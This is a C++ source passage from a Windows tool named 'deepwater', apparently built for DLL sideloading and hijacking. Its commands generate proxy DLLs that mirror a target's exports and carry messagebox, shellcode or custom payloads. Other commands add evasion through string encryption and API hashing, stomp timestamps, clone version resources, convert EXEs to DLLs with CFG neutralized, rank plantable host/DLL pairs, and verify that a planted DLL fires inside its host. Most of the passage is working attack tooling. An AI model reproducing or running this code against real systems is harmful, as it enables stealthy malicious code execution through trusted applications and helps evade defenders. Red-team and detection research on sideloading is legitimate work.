        std::fprintf(stderr,
                     "error: %s is not a DLL (EXE-to-DLL conversion is Phase 5)\n",
                     base.c_str());
        return 1;
    }

    // absolute path of this exe: build.bat runs the stomp step through it
    {
        char mod[MAX_PATH] = {};
        const DWORD n = GetModuleFileNameA(nullptr, mod, MAX_PATH);
        if (n > 0 && n < MAX_PATH) opts.deepwater_exe = mod;
    }

    const ProxyProject p = write_proxy_project(img, opts);
    if (!p.ok) {
        std::fprintf(stderr, "error: %s\n", p.error.c_str());
        return 1;
    }

    // summary
    size_t forwarded = 0;
    for (const auto& e : img.exports) if (e.forwarded) ++forwarded;
    const char* arch = img.machine == 0x8664 ? "x64" : "x86";

    std::printf("proxy project: %s\n", opts.out_dir.c_str());
    std::printf("  target : %s (%s, %zu exports)\n", target.c_str(), arch,
                img.exports.size());
    std::printf("  mirror : %zu exports -> proxy.def + %zu jump stubs",
                img.exports.size(), img.exports.size());
    if (forwarded)
        std::printf(" (%zu forwarded, resolved via %s)", forwarded,
                    opts.api_hash ? "hash recursion" : "GetProcAddress");
    std::printf("\n");
    const char* payload_name =
        opts.payload == PayloadKind::MessageBox ? "messagebox" :
        opts.payload == PayloadKind::Shellcode  ? "shellcode"  :
        opts.payload == PayloadKind::Custom     ? "custom"     : "none";
    std::printf("  payload: %s, %s\n", payload_name,
                opts.defer ? "deferred to thread pool" : "direct DllMain call");
    if (opts.encrypt_strings || opts.api_hash) {
        std::printf("  evade  : ");
        if (opts.encrypt_strings) std::printf("string encryption");
        if (opts.encrypt_strings && opts.api_hash) std::printf(" + ");
        if (opts.api_hash) std::printf("API hashing");
        std::printf("\n");
    }
    if (p.version_cloned) {
        const VersionResource vr = extract_version_resource(img);
        std::printf("  version: cloned RT_VERSION (LANG 0x%03X, %zu bytes)\n",
                    vr.language, vr.bytes.size());
    } else {
        std::printf("  version: %s\n", p.note.c_str());
    }
    if (!opts.deepwater_exe.empty() && opts.emit_build_bat) {
        std::printf("  stomp  : TimeDateStamp 0x%08X wired into build.bat\n",
                    img.timestamp);
    } else if (opts.emit_build_bat) {
        std::printf("  stomp  : skipped (deepwater path unknown)\n");
    }
    std::printf("  files  :");
    for (size_t i = 0; i < p.files.size(); ++i) {
        std::printf("%s %s", i ? " +" : "", fs::path(p.files[i]).filename().string().c_str());
    }
    std::printf("\nnext: deepwater build \"%s\" (or run its build.bat)\n",
                opts.out_dir.c_str());
    return 0;
}

int cmd_stomp(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }
    const std::string file = argv[2];

    bool have_ts = false;
    uint32_t ts = 0;
    for (int i = 3; i < argc; ++i) {
        if (std::strcmp(argv[i], "--ts") == 0 && i + 1 < argc) {
            const char* v = argv[++i];
            char* end = nullptr;
            const unsigned long parsed = std::strtoul(v, &end, 0);
            if (end == v || (end && *end != '\0') || parsed > 0xFFFFFFFFul) {
                std::fprintf(stderr, "error: bad --ts value '%s' (dec or 0x hex)\n", v);
                return 2;
            }
            ts = static_cast<uint32_t>(parsed);
            have_ts = true;
        } else {
            std::fprintf(stderr, "error: unknown flag '%s'\n", argv[i]);
            return 2;
        }
    }
    if (!have_ts) {
        std::fprintf(stderr, "error: stomp needs --ts <value>\n");
        return 2;
    }

    const PeImage img = parse_pe_file(file);
    if (!img.valid) {
        std::fprintf(stderr, "error: %s: %s\n", file.c_str(), img.error.c_str());
        return 1;
    }
    std::string err;
    if (!stomp_timestamp(file, ts, err)) {
        std::fprintf(stderr, "error: %s\n", err.c_str());
        return 1;
    }
    std::printf("stomp: %s TimeDateStamp 0x%08X -> 0x%08X\n", file.c_str(),
                img.timestamp, ts);
    return 0;
}

int cmd_craft(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }
    // deepwater craft <proxy.dll> <payload> -o <out.dll> [--no-deflate]
    CraftCmdOptions opts;
    opts.proxy_dll = argv[2];
    opts.payload = argv[3];
    // default: overwrite the proxy DLL in place
    opts.out_path = opts.proxy_dll;
    for (int i = 4; i < argc; ++i) {
        if (std::strcmp(argv[i], "-o") == 0 && i + 1 < argc) {
            opts.out_path = argv[++i];
        } else if (std::strcmp(argv[i], "--no-deflate") == 0) {
            opts.deflate = false;
        } else {
            std::fprintf(stderr, "craft: unknown option %s\n", argv[i]);
            return 2;
        }
    }
    if (opts.proxy_dll.empty() || opts.payload.empty()) {
        print_usage();
        return 2;
    }
    std::printf("%-14s: %s + %s\n", "craft", opts.proxy_dll.c_str(),
                opts.payload.c_str());
    CraftResult r = craft_dll(opts);
    if (!r.ok) {
        std::fprintf(stderr, "craft failed: %s\n", r.error.c_str());
        return 1;
    }
    for (const auto& n : r.notes) std::printf("  %s\n", n.c_str());
    return 0;
}

int cmd_convert(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }

    std::string in, out;
    bool keep_cfg = false;
    for (int i = 2; i < argc; ++i) {
        if (std::strcmp(argv[i], "-o") == 0 && i + 1 < argc) {
            out = argv[++i];
        } else if (std::strcmp(argv[i], "--keep-cfg") == 0) {
            keep_cfg = true;
        } else if (in.empty()) {
            in = argv[i];
        } else {
            std::fprintf(stderr, "error: unknown argument '%s'\n", argv[i]);
            return 2;
        }
    }
    if (in.empty() || out.empty()) {
        std::fprintf(stderr, "error: convert needs <exe> and -o <out.dll>\n");
        return 2;
    }

    // canonical paths so the input-overwrite guard compares like with like
    auto full = [](const std::string& p) {
        char buf[MAX_PATH] = {};
        const DWORD n = GetFullPathNameA(p.c_str(), MAX_PATH, buf, nullptr);
        return (n > 0 && n < MAX_PATH) ? std::string(buf) : p;
    };
    const std::string in_full = full(in);
    const std::string out_full = full(out);

    const PeImage before = parse_pe_file(in);
    if (!before.valid) {
        std::fprintf(stderr, "error: %s: %s\n", in.c_str(), before.error.c_str());
        return 1;
    }

    PeImage img = before;
    ConvertOptions co;
    co.in_path = in_full;
    co.out_path = out_full;
    co.keep_cfg = keep_cfg;
    const ConvertResult cr = convert_exe_to_dll(img, co);
    if (!cr.ok) {
        std::fprintf(stderr, "error: convert: %s\n", cr.error.c_str());
        return 1;
    }

    std::error_code ec;
    if (fs::exists(out_full, ec)) {
        std::fprintf(stderr, "error: output exists: %s (remove it first)\n",
                     out_full.c_str());
        return 1;
    }
    {
        std::ofstream f(out_full, std::ios::binary | std::ios::trunc);
        if (!f) {
            std::fprintf(stderr, "error: cannot write %s\n", out_full.c_str());
            return 1;
        }
        f.write(reinterpret_cast<const char*>(img.bytes.data()),
                static_cast<std::streamsize>(img.bytes.size()));
        if (!f) {
            std::fprintf(stderr, "error: short write to %s\n", out_full.c_str());
            return 1;
        }
    }

    // the summary must come from the artifact on disk, not our memory image
    const PeImage back = parse_pe_file(out_full);
    if (!back.valid) {
        std::fprintf(stderr, "error: written file does not parse: %s\n",
                     back.error.c_str());
        return 1;
    }

    std::printf("convert: %s -> %s\n", in.c_str(), out_full.c_str());
    std::printf("  target  : %s (%s), timestamp %s (preserved)\n",
                base_name_of(in).c_str(), machine_str(back.machine),
                hex32(back.timestamp).c_str());
    std::printf("  oep     : %s (original entry, exported as OEP)\n",
                hex32(cr.oep_rva).c_str());
    std::printf("  entry   : %s (injected DllMain stub, section .dwstub @ %s)\n",
                hex32(cr.entry_rva).c_str(), hex32(cr.section_rva).c_str());
    std::printf("  exports : %zu (OEP -> bridge -> original entry)\n",
                back.exports.size());
    std::printf("  cfg     : %s\n",
                cr.cfg_neutralized
                    ? "neutralized (GuardCF dllchar bit + load-config GuardFlags cleared)"
                    : "left enabled (--keep-cfg)");
    for (const auto& n : cr.notes) {
        std::printf("  note    : %s\n", n.c_str());
    }
    std::printf("  checksum: 0x%08X -> 0x%08X (recomputed)\n",
                cr.old_checksum, cr.new_checksum);
    std::printf("  out     : %s (%llu bytes)\n", out_full.c_str(),
                static_cast<unsigned long long>(back.bytes.size()));
    std::printf("next: rundll32.exe \"%s\",OEP\n", out_full.c_str());
    return 0;
}

int cmd_build(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }

    BuildOptions bo;
    for (int i = 2; i < argc; ++i) {
        if (std::strcmp(argv[i], "-o") == 0 && i + 1 < argc) {
            bo.out_name = argv[++i];
        } else if (std::strcmp(argv[i], "--tool") == 0 && i + 1 < argc) {
            bo.tool = argv[++i];
        } else if (std::strcmp(argv[i], "--arch") == 0 && i + 1 < argc) {
            bo.arch = argv[++i];
        } else if (std::strcmp(argv[i], "--no-stomp") == 0) {
            bo.no_stomp = true;
        } else if (std::strcmp(argv[i], "--verbose") == 0) {
            bo.verbose = true;
        } else if (bo.dir.empty()) {
            bo.dir = argv[i];
        } else {
            std::fprintf(stderr, "error: unknown argument '%s'\n", argv[i]);
            return 2;
        }
    }
    if (bo.dir.empty()) {
        std::fprintf(stderr,
                     "error: build needs <dir> (the generated proxy project)\n");
        return 2;
    }
    if (bo.tool != "auto" && bo.tool != "msvc" && bo.tool != "mingw") {
        std::fprintf(stderr, "error: --tool must be auto|msvc|mingw\n");
        return 2;
    }
    if (!bo.arch.empty() && bo.arch != "x64" && bo.arch != "x86") {
        std::fprintf(stderr, "error: --arch must be x64|x86\n");
        return 2;
    }

    const BuildResult br = build_project(bo);

    // header — from the metadata the build settled on (even when it failed
    // early, meta carries whatever was recovered)
    std::printf("build: %s", bo.dir.c_str());
    if (br.meta.found) {
        std::printf(" (out=%s arch=%s",
                    br.meta.out_name.empty() ? "?" : br.meta.out_name.c_str(),
                    br.meta.arch.empty() ? "?" : br.meta.arch.c_str());
        if (br.meta.have_ts) std::printf(" ts=0x%08X", br.meta.ts);
        std::printf(", %s)", br.meta.source.c_str());
    }
    std::printf("\n");
    if (!br.toolchain.empty())
        std::printf("  toolchain: %s\n", br.toolchain.c_str());

    auto print_lines = [](const std::string& out, size_t max_lines) {
        std::vector<std::string> lines;
        std::istringstream is(out);
        std::string l;
        while (std::getline(is, l)) {
            if (!l.empty() && l.back() == '\r') l.pop_back();
            lines.push_back(l);
        }
        size_t from = lines.size() > max_lines ? lines.size() - max_lines : 0;
        if (from) std::printf("      ... (%zu earlier lines)\n", from);
        for (; from < lines.size(); ++from)
            std::printf("      %s\n", lines[from].c_str());
    };

    const size_t n = br.steps.size();
    for (size_t i = 0; i < n; ++i) {
        const BuildStep& s = br.steps[i];
        std::printf("  [%zu/%zu] %s ... ", i + 1, n, s.label.c_str());
        if (!s.started)      std::printf("not started\n");
        else if (s.exit_code != 0) std::printf("exit %u\n", s.exit_code);
        else                 std::printf("ok\n");
        if (bo.verbose) print_lines(s.output, 400);
    }

    if (!br.ok) {
        // the failing step's output is the diagnosis — show its tail
        if (!br.steps.empty() && !br.steps.back().output.empty()) {
            std::printf("  ---- %s output ----\n", br.steps.back().label.c_str());
            print_lines(br.steps.back().output, 40);
        }
        std::fprintf(stderr, "error: %s\n", br.error.c_str());
        return 1;
    }

    if (br.stomped_ts != 0)
        std::printf("  stomp  : TimeDateStamp -> 0x%08X\n", br.stomped_ts);

    std::error_code ec;
    const auto sz = std::filesystem::file_size(br.dll_path, ec);
    std::printf("  out    : %s (%llu bytes)\n", br.dll_path.c_str(),
                ec ? 0ULL : static_cast<unsigned long long>(sz));
    std::printf("next: copy \"%s\" beside the host EXE to exercise the "
                "sideload\n", br.dll_path.c_str());
    return 0;
}

// ---------------------------------------------------------------------------
// Phase 7: end-to-end workflow commands
// ---------------------------------------------------------------------------

// Print one assessment line: "[ok] label" / "[FAIL] label".
struct CheckList {
    std::vector<bool> results;
    bool add(bool ok, const std::string& label) {
        std::printf("  [%s] %s\n", ok ? "ok  " : "FAIL", label.c_str());
        results.push_back(ok);
        return ok;
    }
    size_t failed() const {
        size_t n = 0;
        for (bool b : results) if (!b) ++n;
        return n;
    }
};

std::string sig_line(const Assessment& a) {
    if (a.trust.valid) return "VALID (embedded)";
    if (a.has_blob) return "INVALID (blob present, rejected: " + a.trust.status_text + ")";
    if (a.catalog.verified) {
        const size_t slash = a.catalog.catalog_path.find_last_of("\\/");
        return "ABSENT, catalog VALID (" +
               (slash == std::string::npos ? a.catalog.catalog_path
                                           : a.catalog.catalog_path.substr(slash + 1)) + ")";
    }
    if (a.catalog.member) return "ABSENT, catalog INVALID (" + a.catalog.status_text + ")";
    return a.catalog.checked ? "ABSENT (unsigned)" : "ABSENT (catalog not checked)";
}

// triage <file>: the decision view — verdict first, then the evidence and
// the one-liners; -o writes the full Markdown assessment.
int cmd_triage(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }

    std::string target, out_md, dataset_opt;
    for (int i = 2; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "-o" && i + 1 < argc) out_md = argv[++i];
        else if (a == "--dataset" && i + 1 < argc) dataset_opt = argv[++i];
        else if (a == "--full") { /* report detail is already complete */ }
        else if (target.empty()) target = a;
        else {
            std::fprintf(stderr, "error: unknown argument '%s'\n", a.c_str());
            return 2;
        }
    }
    if (target.empty()) { print_usage(); return 2; }

    HijackDataset store;
    const HijackDataset* ds = setup_dataset(dataset_opt, store);

    const Assessment a = assess_file(target, ds);
    if (!a.ok) {
        std::fprintf(stderr, "error: %s: %s\n", target.c_str(), a.error.c_str());
        return 1;
    }

    const Verdict& v = a.verdict;
    std::printf("%-14s: %s\n", "triage", target.c_str());
    std::printf("verdict        : %s\n", v.summary.c_str());
    std::printf("  score        : %.2f  %s  (E %.0f / I %.0f / C %.0f)\n",
                v.score, tier_str(v.tier), v.bands.exploitability, v.bands.impact,
                v.bands.confidence);
    std::printf("  role         : %s\n", role_str(v.role));
    std::printf("  trust        : %s%s\n", a.trusted ? "holds" : "does NOT hold",
                a.from_catalog ? " (catalog)" : (a.has_blob ? " (embedded)" : ""));
    if (ds && ds->ok) {
        if (v.documented_vulns > 0) {
            if (v.role == Role::Target) {
                std::printf("  dataset      : documented (%s) — %zu vulnerable executable(s)\n",
                            v.documented_vendor.empty() ? "no vendor"
                                                        : v.documented_vendor.c_str(),
                            v.documented_vulns);
            } else {
                std::printf("  dataset      : documented (%s) — vulnerable host for %zu DLL entry(ies)\n",
                            v.documented_vendor.empty() ? "no vendor"
                                                        : v.documented_vendor.c_str(),
                            v.documented_vulns);
            }
        } else {
            std::printf("  dataset      : not documented in HijackLibs\n");
        }
    } else {
        std::printf("  dataset      : not loaded (HijackLibs cross-reference unavailable)\n");
    }
    for (const auto& s : v.reasons)   std::printf("  + %s\n", s.c_str());
    for (const auto& s : v.penalties) std::printf("  - %s\n", s.c_str());
    for (const auto& s : v.blockers)  std::printf("  ! %s\n", s.c_str());

    std::printf("file           : %s %s, %zu bytes, %s (%s)\n",
                a.img.pe32_plus ? "PE32+" : "PE32", a.img.is_dll ? "DLL" : "EXE",
                a.img.bytes.size(), hex32(a.img.timestamp).c_str(),
                iso_utc(a.img.timestamp).c_str());
    std::printf("signature      : %s\n", sig_line(a).c_str());
    std::printf("protections    : %s\n", protection_summary(a.prot).c_str());
    std::printf("dynamic        : %zu loader APIs, LoadLibrary %s, %zu DLL strings\n",
                a.dyn.imported.size(), a.dyn.has_loadlibrary ? "yes" : "no",
                a.dyn.dll_strings.size());

    if (!out_md.empty()) {
        const std::string md = render_triage_markdown(a);
        std::ofstream f(out_md, std::ios::binary);
        if (!f) {
            std::fprintf(stderr, "error: cannot write %s\n", out_md.c_str());
            return 1;
        }
        f << "\xEF\xBB\xBF" << md; // UTF-8 BOM: Windows tools render it right
        std::printf("report         : %s (%zu bytes)\n", out_md.c_str(), md.size());
    } else {
        std::printf("next           : deepwater report \"%s\" -o report.md"
                    "   |   deepwater pair \"%s\"\n",
                    target.c_str(), target.c_str());
    }
    return 0;
}

// pair <file>: ranked sideload pairs — a host's plantable target DLLs, or a
// target DLL's documented vulnerable hosts.
int cmd_pair(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }

    std::string target, dataset_opt;
    bool full = false;
    for (int i = 2; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "--full") full = true;
        else if (a == "--dataset" && i + 1 < argc) dataset_opt = argv[++i];
        else if (target.empty()) target = a;
        else {
            std::fprintf(stderr, "error: unknown argument '%s'\n", a.c_str());
            return 2;
        }
    }
    if (target.empty()) { print_usage(); return 2; }

    HijackDataset store;
    const HijackDataset* ds = setup_dataset(dataset_opt, store);

    const PairResult pr = pair_analyze(target, ds);
    if (!pr.ok) {
        std::fprintf(stderr, "error: %s: %s\n", target.c_str(), pr.error.c_str());
        return 1;
    }

    std::printf("%-14s: %s\n", "pair", pr.subject.c_str());
    std::printf("role           : %s  score %.2f  %s\n", role_str(pr.role),
                pr.verdict.score, tier_str(pr.verdict.tier));
    std::printf("verdict        : %s\n", pr.verdict.summary.c_str());
    if (!pr.note.empty()) std::printf("note           : %s\n", pr.note.c_str());
    if (pr.pairs.empty()) {
        std::printf("pairs          : none\n");
        return 0;
    }

    std::printf("pairs          : %zu (%zu documented, %zu scored)\n",
                pr.pairs.size(), pr.documented_count, pr.scored_count);
    const size_t cap = full ? pr.pairs.size() : std::min<size_t>(pr.pairs.size(), 25);
    for (size_t i = 0; i < cap; ++i) {
        const PairCandidate& c = pr.pairs[i];
        char score[40];
        if (c.on_disk)
            std::snprintf(score, sizeof(score), "%.2f %-11s", c.score, tier_str(c.tier));
        else
            std::snprintf(score, sizeof(score), "%-17s", "not on disk");
        std::printf("  %s %-28s %-19s %s\n", c.documented ? "[doc]" : "[ - ]",
                    c.counterpart.c_str(), score, c.location.c_str());
        if (!c.detail.empty())
            std::printf("         %s\n", c.detail.c_str());
    }
    if (pr.pairs.size() > cap)
        std::printf("  ... (+%zu more, --full)\n", pr.pairs.size() - cap);
    return 0;
}

// test <dll>: does a built artifact actually hold up? Parse-level parity
// against the original (exports/ordinals/module/timestamp), version-resource
// parity through version.dll's own APIs, then a live LoadLibrary +
// GetProcAddress sweep over every export. Exit 0 only when every check passes.
int cmd_test(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }

    std::string target, against, host;
    bool no_load = false;
    for (int i = 2; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "--against" && i + 1 < argc) against = argv[++i];
        else if (a == "--host" && i + 1 < argc) host = argv[++i];
        else if (a == "--no-load") no_load = true;
        else if (target.empty()) target = a;
        else {
            std::fprintf(stderr, "error: unknown argument '%s'\n", a.c_str());
            return 2;
        }
    }
    if (target.empty()) { print_usage(); return 2; }

    std::printf("%-14s: %s\n", "test", target.c_str());
    CheckList cl;

    const PeImage dll = parse_pe_file(target);
    if (!cl.add(dll.valid && dll.is_dll,
                dll.valid ? (std::string("parse: valid ") + (dll.is_dll ? "DLL " : "EXE ") +
                             machine_str(dll.machine))
                          : "parse: " + dll.error)) {
        std::printf("result         : FAIL (%zu checks, %zu failed)\n",
                    cl.results.size(), cl.failed());
        return 1;
    }

    if (!against.empty()) {
        const PeImage tgt = parse_pe_file(against);
        if (cl.add(tgt.valid, "against: parses (" + against + ")") && tgt.valid) {
            cl.add(dll.machine == tgt.machine,
                   std::string("machine parity: ") + machine_str(dll.machine) + " == " +
                       machine_str(tgt.machine));
            cl.add(dll.exports.size() == tgt.exports.size(),
                   "export count: " + std::to_string(dll.exports.size()) + " == " +
                       std::to_string(tgt.exports.size()));
            bool names_ok = dll.exports.size() == tgt.exports.size();
            std::string first_bad;
            for (size_t i = 0; i < dll.exports.size() && i < tgt.exports.size(); ++i) {
                if (dll.exports[i].name != tgt.exports[i].name ||
                    dll.exports[i].ordinal != tgt.exports[i].ordinal) {
                    names_ok = false;
                    if (first_bad.empty())
                        first_bad = "@" + std::to_string(tgt.exports[i].ordinal) + " " +
                                   (tgt.exports[i].name.empty() ? "(ordinal)"
                                                                : tgt.exports[i].name);
                }
            }
            cl.add(names_ok, names_ok
                                 ? "export names+ordinals byte-match the target"
                                 : (first_bad.empty()
                                        ? "export surface differs (count or order)"
                                        : "export names+ordinals mismatch (first: " +
                                              first_bad + ")"));
            cl.add(dll.export_module == tgt.export_module,
                   "module name: '" + dll.export_module + "' == '" + tgt.export_module + "'");
            char ts[96];
            std::snprintf(ts, sizeof(ts), "timestamp: %s == target %s%s",
                          hex32(dll.timestamp).c_str(), hex32(tgt.timestamp).c_str(),
                          dll.timestamp == tgt.timestamp ? " (stomp held)" : "");
            cl.add(dll.timestamp == tgt.timestamp, ts);
        }
    }

    // version-resource parity through version.dll's own APIs (resolved at
    // runtime — no extra link dependency). Note the real signature: the
    // return value IS the size (0 = no version info); the out-param is a
    // handle the API zeroes.
    if (!against.empty()) {
        using GvfiSz = DWORD(WINAPI*)(LPCWSTR, LPDWORD);
        HMODULE ver = LoadLibraryW(L"version.dll");
        const GvfiSz fn = ver
            ? reinterpret_cast<GvfiSz>(GetProcAddress(ver, "GetFileVersionInfoSizeW"))
            : nullptr;
        if (fn == nullptr) {
            cl.add(false, "version resource: GetFileVersionInfoSizeW unavailable");
        } else {
            DWORD dummy_a = 0, dummy_b = 0;
            const DWORD sz_tgt = fn(widen(against).c_str(), &dummy_a);
            const DWORD sz_dll = fn(widen(target).c_str(), &dummy_b);
            const bool has_tgt = sz_tgt > 0, has_dll = sz_dll > 0;
            // parity: both absent, or both present with the same size.
            // one-sided presence means the clone did not survive.
            const bool parity = has_tgt == has_dll && (!has_tgt || sz_tgt == sz_dll);
            char lbl[176];
            if (!has_tgt && !has_dll) {
                std::snprintf(lbl, sizeof(lbl),
                              "version resource: absent in both (parity holds)");
            } else if (parity) {
                std::snprintf(lbl, sizeof(lbl),
                              "version resource parity: target %lu bytes, built %lu bytes",
                              static_cast<unsigned long>(sz_tgt),
                              static_cast<unsigned long>(sz_dll));
            } else {
                std::snprintf(lbl, sizeof(lbl),
                              "version resource MISMATCH: target %lu bytes, built %lu bytes",
                              static_cast<unsigned long>(sz_tgt),
                              static_cast<unsigned long>(sz_dll));
            }
            cl.add(parity, lbl);
        }
        if (ver) FreeLibrary(ver);
    }

    // live check: LoadLibrary must succeed and every export must resolve
    // (GetProcAddress follows forwarders on its own).
    if (!no_load) {
        const HMODULE h = LoadLibraryW(widen(target).c_str());
        if (cl.add(h != nullptr,
                   h ? "load: LoadLibrary succeeded"
                         : "load: LoadLibrary failed (error " +
                               std::to_string(GetLastError()) + ")")) {
            size_t total = 0, resolved = 0, forwarded = 0;
            for (const auto& e : dll.exports) {
                ++total;
                const FARPROC p = e.name.empty()
                    ? GetProcAddress(h, reinterpret_cast<LPCSTR>(
                                             static_cast<uintptr_t>(e.ordinal)))
                    : GetProcAddress(h, e.name.c_str());
                if (p != nullptr) {
                    ++resolved;
                    if (e.forwarded) ++forwarded;
                }
            }
            char lbl[160];
            std::snprintf(lbl, sizeof(lbl),
                          "exports resolve: %zu/%zu GetProcAddress (%zu forwarded)",
                          resolved, total, forwarded);
            cl.add(total > 0 && resolved == total, lbl);
            FreeLibrary(h);
        }
    }

    // the artifact must be one of the modules its host actually imports
    if (!host.empty()) {
        const PeImage h = parse_pe_file(host);
        bool found = false;
        if (h.valid) {
            const std::string want = lower_copy(base_name_of(target));
            for (const auto& m : h.imports) {
                if (lower_copy(m.dll) == want) { found = true; break; }
            }
        }
        cl.add(found, h.valid
                          ? "host pair: " + base_name_of(target) + " is imported by " +
                                base_name_of(host)
                          : "host pair: cannot parse " + host);
    }

    const size_t failed = cl.failed();
    std::printf("result         : %s (%zu checks, %zu failed)\n",
                failed == 0 ? "PASS" : "FAIL", cl.results.size(), failed);
    return failed == 0 ? 0 : 1;
}

// validate <host.exe> <proxy.dll>: the runtime half of the proof. Stage the
// pair in a private sandbox, run the host with and without the planted DLL
// (the proxy-less run is the control), require the payload MessageBox to
// fire inside the host, read the loaded module's path off the live process
// to confirm the planted copy is what loaded, and demand crash-free exit +
// stdout parity with the control so a crash cannot pass as success.
int cmd_validate(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 4) { print_usage(); return 2; }

    ValidateOptions vo;
    std::string host, dll;
    for (int i = 2; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "--no-box") vo.expect_box = false;
        else if (a == "--keep") vo.keep_sandbox = true;
        else if (a == "--timeout" && i + 1 < argc) {
            const int sec = std::atoi(argv[++i]);
            if (sec <= 0) {
                std::fprintf(stderr, "error: --timeout needs seconds > 0\n");
                return 2;
            }
            vo.timeout_ms = sec * 1000;
        }
        else if (host.empty()) host = a;
        else if (dll.empty()) dll = a;
        else {
            std::fprintf(stderr, "error: unknown argument '%s'\n", a.c_str());
            return 2;
        }
    }
    if (host.empty() || dll.empty()) { print_usage(); return 2; }
    vo.host_path = host;
    vo.dll_path = dll;

    std::printf("%-14s: %s + %s\n", "validate", host.c_str(), dll.c_str());
    const ValidateResult r = validate_pair(vo);

    CheckList cl;
    if (!r.error.empty()) {
        cl.add(false, ("setup: " + r.error).c_str());
    } else {
        for (const auto& c : r.checks) cl.add(c.ok, c.label.c_str());
    }
    if (!r.sandbox.empty())
        std::printf("  sandbox      : %s%s\n", r.sandbox.c_str(),
                    vo.keep_sandbox ? " (kept)" : "");
    const size_t failed = cl.failed();
    std::printf("result         : %s (%zu checks, %zu failed)\n",
                failed == 0 ? "PASS" : "FAIL", cl.results.size(), failed);
    return failed == 0 ? 0 : 1;
}

// report <file|dir> -o <out.md>: the Markdown assessment (single file) or
// the directory sweep (scan) as a file.
int cmd_report(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }

    std::string target, out_md, dataset_opt;
    for (int i = 2; i < argc; ++i) {
        const std::string a = argv[i];
        if (a == "-o" && i + 1 < argc) out_md = argv[++i];
        else if (a == "--dataset" && i + 1 < argc) dataset_opt = argv[++i];
        else if (target.empty()) target = a;
        else {
            std::fprintf(stderr, "error: unknown argument '%s'\n", a.c_str());
            return 2;
        }
    }
    if (target.empty() || out_md.empty()) {
        std::fprintf(stderr, "error: report needs <file|dir> and -o <out.md>\n");
        return 2;
    }

    HijackDataset store;
    const HijackDataset* ds = setup_dataset(dataset_opt, store);

    std::string md;
    std::error_code ec;
    if (fs::is_directory(target, ec)) {
        const ScanResult r = scan_directory(target, ds);
        if (!r.ok) {
            std::fprintf(stderr, "error: %s: %s\n", target.c_str(), r.error.c_str());
            return 1;
        }
        md = render_scan_markdown(r, ds);
        std::printf("scan           : %zu files (%zu parsed), %zu trusted,"
                    " %zu Real / %zu Likely / %zu Theoretical / %zu N-A\n",
                    r.files_seen, r.rows.size(), r.trusted, r.n_real, r.n_likely,
                    r.n_theo, r.n_na);
    } else {
        const Assessment a = assess_file(target, ds);
        if (!a.ok) {
            std::fprintf(stderr, "error: %s: %s\n", target.c_str(), a.error.c_str());
            return 1;
        }
        md = render_triage_markdown(a);
        std::printf("triage         : %s — %s (%.2f, %s)\n", target.c_str(),
                    tier_str(a.verdict.tier), a.verdict.score,
                    role_str(a.verdict.role));
    }

    std::ofstream f(out_md, std::ios::binary);
    if (!f) {
        std::fprintf(stderr, "error: cannot write %s\n", out_md.c_str());
        return 1;
    }
    f << "\xEF\xBB\xBF" << md; // UTF-8 BOM: Windows tools render it right
    std::printf("report         : %s (%zu bytes)\n", out_md.c_str(), md.size());
    return 0;
}

// ---------------------------------------------------------------------------
// procmon: live capture. Start Procmon on a backing PML, run the target,
// stop the capture, then classify it through the same report `trace` prints.
// ---------------------------------------------------------------------------

// Start a process and keep the handle (the caller decides when it ends).
bool start_bg(const std::wstring& exe, const std::wstring& args, HANDLE& out,
              std::string& err) {
    std::wstring cmd = L"\"" + exe + L"\"" + (args.empty() ? L"" : L" " + args);
    std::vector<wchar_t> buf(cmd.begin(), cmd.end());
    buf.push_back(L'\0');
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi{};
    if (!CreateProcessW(exe.c_str(), buf.data(), nullptr, nullptr, FALSE,
                        CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
        err = "CreateProcess failed (error " + std::to_string(GetLastError()) + ")";
        return false;
    }
    CloseHandle(pi.hThread);
    out = pi.hProcess;
    return true;
}

bool wait_for_file(const std::string& path, DWORD timeout_ms) {
    const DWORD start = GetTickCount();
    for (;;) {
        std::error_code ec;
        if (fs::is_regular_file(path, ec)) return true;
        if (GetTickCount() - start >= timeout_ms) return false;
        Sleep(100);
    }
}

// true once nothing holds the file exclusively anymore (Procmon released it)
bool file_released(const std::string& path) {
    const HANDLE h = CreateFileW(widen(path).c_str(), GENERIC_READ,
                                 FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                 nullptr, OPEN_EXISTING, 0, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    CloseHandle(h);
    return true;
}

int cmd_procmon(int argc, char** argv) {
    using namespace deepwater;
    if (argc < 3) { print_usage(); return 2; }

    std::string out_pml, procmon_path, target, process;
    std::vector<std::string> targs;
    bool classify = true;
    bool in_target = false; // everything after `--` (or after the target) is the app's
    for (int i = 2; i < argc; ++i) {
        const std::string a = argv[i];
        if (!in_target) {
            if (a == "--") { in_target = true; continue; }
            if (a == "--out" && i + 1 < argc) { out_pml = argv[++i]; continue; }
            if (a == "--procmon" && i + 1 < argc) { procmon_path = argv[++i]; continue; }
            if (a == "--process" && i + 1 < argc) { process = argv[++i]; continue; }
            if (a == "--no-classify") { classify = false; continue; }
        }
        if (target.empty()) target = a;
        else targs.push_back(a);
    }
    if (target.empty()) { print_usage(); return 2; }

    if (out_pml.empty()) out_pml = (fs::current_path() / "deepwater_capture.pml").string();

    // locate Procmon: explicit, then tools/sysinternals beside this exe
    std::string pm = procmon_path;
    if (pm.empty()) {
        char mod[MAX_PATH] = {};
        const DWORD n = GetModuleFileNameA(nullptr, mod, MAX_PATH);
